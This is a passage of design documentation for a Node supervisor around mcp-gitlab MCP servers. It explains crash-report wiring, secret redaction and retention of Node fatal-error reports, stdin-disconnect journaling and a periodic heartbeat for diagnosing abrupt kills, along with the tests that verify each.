   `child.pid` is already known), making the two lines for one launch, and across launches, unambiguously
   pairable by `child_pid=`.
3. **The child now runs with Node's own `--report-on-fatalerror` wired in**, `--report-directory`
   pointed at this role's own log directory (the same one `<role>-supervisor.log`/`<role>-journal.log`
   live in — a report's own filename is never role-prefixed, since Node's default naming already embeds
   a pid and timestamp), so a genuine V8-level fatal error leaves a `report.<timestamp>.<pid>.<seq>.json`
   file behind. `report-guard.cjs`'s `computeReportExecArgv()` also appends
   `--report-exclude-env`/`--report-exclude-network` — but only when this process's own Node recognizes
   them (`process.allowedNodeEnvironmentFlags`, the official detection Node itself exposes, checked
   rather than assumed by a version guess).

**Known limit, stated plainly rather than left as a test-provenance footnote: this does NOT reliably
cover the crash that most likely motivated it.** `--report-on-fatalerror` fires reliably for a genuine
V8-level fatal error — a heap OOM, an engine-detected stack overflow, an internal V8 CHECK — proven, not
merely asserted: `tests/mcp-gitlab-supervisor.test.sh`'s own scenario 8 forces the real child process into
a genuine heap OOM (`MCP_GITLAB_SUPERVISOR_CHILD_EXTRA_ARGV=--max-old-space-size=16`, a fixture that just
grows an array — no explicit throw, no simulated crash, the OOM is real) and asserts a report file
actually lands on disk; measured on this platform at ~150ms, 3/3 reliable, so the scenario runs
unconditionally rather than being skipped by default. It does **not** reliably fire for
a bare-abort-shaped crash, `0xC0000409` with no stderr line — the shape "Why" above identifies as the
likely shape of this project's own originating incident: `process.abort()`/CRT fail-fast bypasses Node's
own `OnFatalError` path entirely, verified empirically twice on this platform (both with
`--report-on-fatalerror` alone and with `--report-on-signal --report-signal=SIGABRT`, neither produces a
report from a deliberate `process.abort()` call), and a host OOM-kill or a `SIGKILL` on the process group
never runs any Node handler at all regardless of which report flag is set. **For that likely shape of
recurrence, the timestamped, pid-paired log lines (points 1-2 above) are the ONLY guaranteed surface —
the report is a bonus that fires for the subset of fatal errors Node's own engine itself detects, never a
substitute for the log lines.** An honest partial fix, documented as partial, is the design here; nothing
below should be read as claiming the report closes this gap completely.

**Redaction, unconditionally, on top of the CLI flags — not only when they are unavailable.**
`--report-exclude-env` only strips the report's own `environmentVariables` object; it does not touch
`commandLine` or the native-stack sections. `report-guard.cjs`'s `sweepReportDir()` — called **both at
supervisor startup (right after the log/report directory is created, before the child is even spawned)
and once, right after the child exits** — runs every report file it finds through the SAME
`redactSecrets()` pass `supervisor.cjs`'s captured stderr and `call-journal.cjs`'s `reason` field already
use, regardless of whether the exclude flags were available. This is deliberately the simpler, strictly
safer of the two designs: redact once, always, rather than branch on which Node this happens to be
running under. **The startup sweep exists for exactly the gap the exit-time sweep alone cannot close:**
if the supervisor itself dies together with (or before) its child — a host OOM-kill, a hard crash, a
`kill -9` on the process group, i.e. exactly the bare-abort/fail-fast crash class the "Known limit"
callout above describes — the `child.on('exit', ...)` handler never runs, and any report Node already
wrote (potentially carrying raw `environmentVariables`, on a runtime without `--report-exclude-env`)
would otherwise sit unredacted on disk indefinitely, swept only if that same role happened to crash
again later. The startup sweep instead redacts it the very next time that role's supervisor launches, no
second crash required — a cheap no-op scan when the directory is empty or already clean.

**Retention: 20 files, 5 MiB combined, whichever cap is hit first — newest-first by mtime.** A report is
one file per crash, not an append-only stream `bounded-log.cjs`'s byte-rotation model already covers, so
it needed its own cap: an uncapped "one file per crash" design is exactly what a crash LOOP would use to
fill the disk. `sweepReportDir()` enforces this the same moment it redacts, at both call sites above.

Proven, not asserted in prose: `tests/mcp-gitlab-report-guard.test.sh` (the module's own logic — exec-argv
detection, redaction with an injected env, retention by count and by byte budget, never-throws on an
impossible directory) and `tests/mcp-gitlab-supervisor.test.sh`'s own added scenarios:
* a real subprocess crash (`process.abort()`) asserting the timestamped, pid-paired log lines AND a
  redacted report file on disk from that one crash (that scenario's own comments record the
  empirically-verified fact that `process.abort()` alone does not trigger Node's automatic report on this
  platform, and why the fixture calls `process.report.writeReport()` explicitly to exercise the
  flag-wiring this Task actually closes);
* a crash-free scenario proving a pre-existing, unredacted report file is redacted by the STARTUP sweep
  specifically — read back while its own long-lived fixture child is still running, strictly before
  `child.on('exit', ...)` could possibly have fired, so the result is attributable to the startup path and
  not the exit-time one (a rework-r1 version of this same scenario used an ordinary, fast-exiting child
  and passed for the wrong reason — the exit-time sweep alone was already enough to redact it, so it
  stayed green even in a scratch copy with the startup sweep deleted entirely; this version closes that
  hole); and
* a genuine heap-OOM scenario (see the "Known limit" callout above) proving the "reliably covers a
  genuine V8-level fatal error" half of that claim automatically, rather than resting on a one-off manual
  observation the way it did before this rework round.

### A fourth surface: client disconnect and the heartbeat (Task #553)

**Why:** a real 2026-09-06 outage — all seven `mcp-gitlab-*` servers dropped in the same session — left
the logs able to rule out every SERVER-side cause conclusively (the call journal's last twelve entries
were all `ok`, `--report-on-fatalerror` produced no dump, `supervisor.cjs`'s own log carried no
`child exited` line, memory was nowhere near this project's own documented leak threshold), yet unable to
say WHY, because of three gaps: `supervisor.cjs` logged its child's death but never its own; on Windows a
process-TREE kill goes through `TerminateProcess`, which no signal handler — this project's own or
Node's — can intercept, making the existing `SIGINT`/`SIGTERM`/`SIGHUP` forwarding loop moot on the
platform this project actually runs on; and `server.cjs` read stdin through `readline` with no
`close`/`end` handler at all, so even an ORDERLY client disconnect left no trace either. An ordinary
disconnect and a hard kill were therefore indistinguishable — both were silence.

**Two additions, one in each file, neither changing any protocol behaviour:**

1. **`server.cjs`'s stdin `close` event is now journaled.** `main()`'s `rl.on('close', ...)` — previously
   a bare `process.exit(0)` — now calls `call-journal.cjs`'s `record()` first, with a NEW, distinct
   outcome value, `"disconnect"` (`tool` always `null` — this is not a `tools/call` outcome, see
   `call-journal.cjs`'s own header for why it is a fourth vocabulary entry rather than an overload of
   `"ok"`/`"refusal"`/`"error"`), `reason` naming this process's own uptime in milliseconds. This is the
   one client-side teardown event genuinely observable on every platform this project runs on, Windows
   included: `readline`'s own `close` fires the moment stdin's pipe is closed at the OS level — there is
   no `TerminateProcess`-shaped bypass for it, because it is not a signal handler at all, it is this
   process reading EOF off its own stdin. A `"disconnect"` line, on its own, now means, unambiguously,
   "the client hung up cleanly" — and its ABSENCE at the moment of an outage means the opposite: this
   process never got the chance to run any JS at all.
2. **`supervisor.cjs` now writes a periodic `[supervisor] heartbeat ...` line** to its own log, on a fixed
   `HEARTBEAT_INTERVAL_MS` timer (five minutes in production — see that constant's own comment in
   `supervisor.cjs` for the full reasoning), for as long as its child is alive, unconditionally on whether
   any MCP traffic is flowing. Its purpose is narrow and deliberate: bracket an abrupt kill in time. A
   supervisor that dies WITH its child (a bare-abort/host-kill, or on Windows specifically a
   whole-process-tree `TerminateProcess`) writes neither a `"child exited"` line nor a `"disconnect"`
   line — the log simply stops — and the LAST heartbeat before that gap is what proves the death was
   sudden, rather than merely arguing it from the absence of anything else (this Task's own "Done when":
   "an abrupt kill is identifiable by a heartbeat that stops, rather than by the absence of any record").
   `MCP_GITLAB_SUPERVISOR_HEARTBEAT_INTERVAL_MS` is a test-only override (the same shape
   `MCP_GITLAB_SUPERVISOR_CHILD_PATH`/`MCP_GITLAB_SUPERVISOR_CHILD_EXTRA_ARGV` already have) — waiting out
   a real five-minute interval is not a reasonable oracle budget.

**Interval choice, stated plainly rather than left implicit:** five minutes is deliberately coarse. This
line exists only to bound a silent gap, never to describe activity (the call journal already does that,
per tool call) — a chattier interval buys nothing for that one job while making the log noisier to read
after a real incident, exactly the trade this Task's own "Done when" warns against ("a heartbeat that
floods it makes the incident harder to find, not easier"). At this project's own fixed 256 KiB/file,
5-file bounded-log.cjs cap, a heartbeat-only log would need roughly nine days of continuous, otherwise-
silent running to fill even the active file — negligible against the budget real captured stderr and
start/exit lines already share it with. The heartbeat deliberately keeps running through a long-idle
session rather than pausing when there is no traffic: a silent server is exactly the case whose death
needs to stay bounded in time, not the case to stop measuring.

**Two further decisions made in this same Task, recorded here rather than left to be guessed at later:**

* **The "starting" line now also names `parent_pid=` (`process.ppid`)** — the process that launched this
  supervisor (the session's own orchestrating process, per `.mcp.json`'s own launch mechanics) — so a
  supervisor/child pid pair can be correlated against the session that spawned it without falling back to
  a separate process-table capture the way this Task's own origin incident had to. A raw OS pid, nothing
  more: this file has no notion of a session id of its own to attach instead.
* **The signal-forwarding loop's own comment now states plainly, not merely implies, that it does not
  cover the Windows kill path** — `SIGINT`/`SIGTERM`/`SIGHUP` forwarding only ever helps for a real POSIX
  signal delivered TO this process; a whole-process-tree `TerminateProcess` on Windows terminates it
  directly, with no signal and no handler ever running, this one included. The heartbeat above exists
  precisely to cover what that handler cannot.

**Reproduced, not merely reasoned about (this Task's own explicit requirement):** both cases were driven
against real subprocesses of the actual `supervisor.cjs`/`server.cjs` from a scratch directory outside
the working tree — a live server's stdin pipe closed from a controlling Node driver (asserting the
`"disconnect"` line lands in the journal, additional to the ordinary per-call entries), and the
supervisor's own process killed abruptly mid-run with a short, overridden heartbeat interval (asserting
several heartbeats land, then genuinely stop, with no `"child exited"` line ever written). The same two
scenarios are now committed oracles: `tests/mcp-gitlab-server.test.sh` scenario 5, and
`tests/mcp-gitlab-supervisor.test.sh` scenario 9.
